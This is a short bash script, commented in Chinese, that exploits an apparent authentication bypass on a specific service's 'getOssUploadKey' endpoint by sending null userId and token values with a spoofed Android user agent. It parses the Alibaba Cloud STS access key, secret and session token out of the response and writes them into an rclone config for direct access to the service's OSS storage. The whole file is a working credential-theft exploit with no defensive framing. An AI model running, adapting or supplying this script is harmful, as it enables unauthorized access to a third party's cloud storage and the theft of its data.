#!/bin/bash

# ===== 硬编码配置 =====
BASE_URL="https://s.boeyu.com/"
CONF="./rclone.conf"
REMOTE="aliyun-sts"
ENDPOINT="oss-cn-beijing.aliyuncs.com"
# =====================

# 🚨 直接利用后门：userId 和 token 传 null
URL="${BASE_URL%/}/user/user/getOssUploadKey?userId=null&token=null"
UA="Dalvik/2.1.0 (Linux; U; Android 14; NDL-W00 Build/HONORNDL-W00)"

echo "[*] 正在请求 OSS 凭证 (免鉴权模式)..."
RESP=$(curl -sk --max-time 10 -A "$UA" "$URL")

# 把返回的 JSON 压成一行，去掉换行符，方便 sed 提取
FLAT_RESP=$(echo "$RESP" | tr -d '\n\r')

# 使用 sed 提取，彻底告别 jq
AK_ID=$(echo "$FLAT_RESP" | sed -n 's/.*"AccessKeyId":"\([^"]*\)".*/\1/p')
AK_SECRET=$(echo "$FLAT_RESP" | sed -n 's/.*"AccessKeySecret":"\([^"]*\)".*/\1/p')
STS_TOKEN=$(echo "$FLAT_RESP" | sed -n 's/.*"SecurityToken":"\([^"]*\)".*/\1/p')
EXPIRATION=$(echo "$FLAT_RESP" | sed -n 's/.*"Expiration":"\([^"]*\)".*/\1/p')

if [ -z "$AK_ID" ] || [ -z "$AK_SECRET" ] || [ -z "$STS_TOKEN" ]; then
    echo "[!] 字段提取失败，服务器返回内容如下："
    echo "$RESP"
    exit 1
fi

mkdir -p "$(dirname "$CONF")"

# 写入 rclone 的标准 S3 配置段
NEW_BLOCK="[${REMOTE}]
type = s3
provider = Alibaba
env_auth = false
access_key_id = ${AK_ID}
secret_access_key = ${AK_SECRET}
session_token = ${STS_TOKEN}
endpoint = ${ENDPOINT}
force_path_style = false
acl = private
override.fast_list = true"

TMP=$(mktemp)
if [ -f "$CONF" ]; then
    # 用 awk 删掉旧的 [REMOTE] 段，保留其他配置
    awk -v sec="[${REMOTE}]" '
        /^\[/ { inblock = ($0 == sec) ? 1 : 0 }
        !inblock { print }
    ' "$CONF" > "$TMP"
fi
printf '%s\n' "$NEW_BLOCK" >> "$TMP"
chmod 600 "$TMP"
mv "$TMP" "$CONF"

# 用 cut 代替 Bash 的字符串截取，防止 mksh 报错
AK_PREFIX=$(echo "$AK_ID" | cut -c 1-10)

echo "[>] 已更新 $CONF"
echo "    remote     : $REMOTE"
echo "    AccessKeyId: ${AK_PREFIX}..."
echo "    Expiration : $EXPIRATION"
